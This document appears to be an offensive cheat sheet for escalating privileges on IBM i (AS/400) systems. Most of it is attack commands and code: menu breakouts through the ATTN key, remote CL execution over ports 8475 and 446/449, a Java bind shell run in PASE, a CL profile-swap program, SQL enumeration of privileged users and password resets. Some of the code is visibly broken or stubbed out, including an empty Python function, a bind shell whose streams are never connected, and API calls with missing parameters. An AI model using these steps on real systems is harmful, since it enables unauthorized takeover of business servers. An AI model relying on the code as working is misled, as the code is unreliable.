# IBM i (AS/400) Privilege Escalation

IBM i (formerly AS/400, iSeries) = legacy platform at financial institutions, telcos, enterprises. Object-based authority model, integrated DB2, multi-protocol exposure create LPE paths distinct from Linux/Windows. Low-priv user restricted to menu-based interface can break out via ATTN key interrupt, bypass `LMTCPB` entirely through Remote Command API on port 8475, escalate to `*ALLOBJ` authority via misconfigured User Profile object permissions or authority adoption programs.

## Indicators

- IBM i system w/ TN5250 (port 23), Remote Command API (port 8475), or DDM (ports 446/449) exposed
- User profiles w/ `LMTCPB(*YES)` — indicates restrictions enforced at presentation layer only
- Security level (`QSECURITY`) of 40 or below — profile swapping + authority adoption less controlled
- User profiles w/ `*ALLOBJ` or `*SECADM` granted `*USE` authority to `*PUBLIC`
- Programs w/ `USEADOPT(*YES)` owned by privileged users — authority adoption escalation path
- Weak "username equals password" credentials on service accounts

---

## Variant 1: ATTN Key Breakout from Initial Program / LMTCPB Bypass

`LMTCPB` enforcement only at 5250 presentation layer, not OS command processing level. ATTN (Attention Interrupt) key triggers system-level interrupt handler outside LMTCPB enforcement boundary.

Two breakout paths:
1. **ATTN key → Operational Assistant menu (F9 for CL command line)**: Direct CL access from any restricted 5250 session
2. **ATTN key → System Request menu (option 2) → SBMJOB**: Submit job calling `QSYS/QCMD` (CL command processor) — LMTCPB doesn't apply to submitted jobs

```
# Step 1: Connect via TN5250 terminal emulator (port 23)
# Path A: Press ATTN → Operational Assistant → F9 → CL command line
# Path B: Press ATTN → System Request → option 2 → submit:
OPTION(*IMMED) SBMJOB CMD(CALL QSYS/QCMD)

# Once at CL command line — enumerate user profiles:
WRKUSRPRF USRPRF(*ALL) TYPE(*BASIC) OUTPUT(*OUTFILE) OUTFILE(PENTEST/USERDB)

# Check object authority on high-privilege profiles:
WRKOBJ <TARGET_PROFILE> *USRPRF
# If *USE granted to *PUBLIC → profile swappable by any authenticated user
```

---

## Variant 2: Remote Command API Bypass (Port 8475)

IBM i exposes Remote Command API on port 8475 (used by IBM i Access client tools). Provides complete CL command execution **not** subject to `LMTCPB` regardless of user profile setting — enforcement only applies to 5250 and FTP.

```python
import socket

def send_ibmi_command(host, port, username, password, command):
    # Connect to port 8475 (IBM i Remote Command Service)
    # Send CL command — LMTCPB(*YES) on user profile is ignored at this layer
    pass

# Use channel to:
# - Create bind shells (via PASE Java)
# - Modify user profiles (CHGUSRPRF)
# - Grant authority (GRTOBJAUT)
# - Submit jobs under different user contexts
```

```bash
nmap -p 23,449,446,8470,8471,8472,8473,8474,8475,8476 <target>
# Port 23: TN5250; Port 449/446: DDM; Ports 8470-8476: IBM i Navigator/web admin
openssl s_client -connect <target>:992  # Check TLS cert for system identification
```

---

## Variant 3: PASE Bind Shell and CL Command Execution

Every IBM i has PASE (Portable Application Solutions Environment) — full UNIX subsystem w/ shell, file system, Java runtime. Once command exec achieved, PASE provides persistent env + bridge into native IBM i layer via `system` command.

```bash
cat > /tmp/Shell.java << 'EOF'
import java.net.*;
import java.io.*;
public class Shell {
    public static void main(String[] a) throws Exception {
        ServerSocket srv = new ServerSocket(4444);
        Socket s = srv.accept();
        Process p = Runtime.getRuntime().exec("sh");
    }
}
EOF
javac /tmp/Shell.java
java -cp /tmp Shell

# Native CL commands from PASE:
system "DSPUSRPRF USRPRF(*ALL)"

# Direct SQL access to system catalogs:
db2 "SELECT AUTHORIZATION_NAME, SPECIAL_AUTHORITIES FROM QSYS2.USER_INFO WHERE SPECIAL_AUTHORITIES LIKE '%*ALLOBJ%'"
```

---

## Variant 4: SQL-Based Enumeration via QSYS2 Catalogs

Integrated DB2 makes all system config queryable via SQL through `QSYS2` views from STRSQL or `db2` in PASE.

```sql
-- Users with *ALLOBJ
SELECT AUTHORIZATION_NAME, TEXT_DESCRIPTION
FROM QSYS2.USER_INFO
WHERE SPECIAL_AUTHORITIES LIKE '%*ALLOBJ%';

-- Users with *SECADM (can create/modify user profiles)
SELECT AUTHORIZATION_NAME
FROM QSYS2.USER_INFO
WHERE SPECIAL_AUTHORITIES LIKE '%*SECADM%';

-- System security level (40 common in production; 50 is most restrictive)
SELECT SYSTEM_VALUE_NAME, CURRENT_NUMERIC_VALUE
FROM QSYS2.SYSTEM_VALUE_INFO
WHERE SYSTEM_VALUE_NAME = 'QSECURITY';

-- Authority-adopting programs (run w/ owner's authority)
SELECT SYSTEM_SCHEMA_NAME, SYSTEM_OBJECT_NAME, OBJECT_TYPE, OWNER
FROM QSYS2.OBJECT_STATISTICS
WHERE USEADOPT = 'YES';
```

---

## Variant 5: Profile Swap via QSYGETPH / QWTSETP APIs

If high-privilege profile has `*USE` authority granted to `*PUBLIC`, any authenticated user can obtain profile handle via `QSYGETPH` and swap to it via `QWTSETP`.

```cl
/* CL program to perform profile swap */
PGM PARM(&U)
   DCL VAR(&U) TYPE(*CHAR) LEN(10)
   DCL VAR(&E) TYPE(*CHAR) LEN(4)
   DCL VAR(&H) TYPE(*CHAR) LEN(10)

   CHGVAR VAR(%BIN(&E)) VALUE(0)
   CALL PGM(QSYGETPH) PARM(&U)        /* Get profile handle for target user */
   CHGVAR VAR(%BIN(&E)) VALUE(0)
   CALL PGM(QWTSETP)                  /* Swap to that profile */
ENDPGM
```

```
CALL PENTEST/PRIVESC <ALLOBJ_PROFILE>
/* With *SECADM: */
CHGUSRPRF USRPRF(TARGET_USER) PASSWORD(new_password)
```

---

## Variant 6: DDM Service Execution Bypass

DDM (Distributed Data Management) service on ports 446/449 provides remote CL command execution. When TN5250 restricted by exit programs, DDM often lacks equivalent exit program protections → alternative command execution path.

```bash
nmap -p 446,449 <target>
# Connect via IBM i Access tools or JT400 library
# DDM: remote file access, remote CL command exec (QCMDEXC)
# Often bypasses exit programs applied to TN5250
```

---

## Key Takeaways

- `LMTCPB` not security boundary — restricts only 5250 and FTP; Remote Command API on port 8475 bypasses entirely w/o additional privileges
- Profile swapping via `QSYGETPH`/`QWTSETP` possible whenever privileged profile grants `*USE` to `*PUBLIC` — common misconfiguration in large user populations
- PASE provides full UNIX env w/ Java available on every IBM i installation — bind shells + persistent access w/o installing additional software
- SQL via `QSYS2` catalogs enables comprehensive enumeration of users, authorities, system values, network services, and authority-adopting programs from any SQL-capable connection
- DDM service (ports 446/449) = frequently overlooked alternative exec path bypassing exit program restrictions on TN5250
- IBM i commonly exposes 60+ network ports across various services — large, under-monitored attack surface
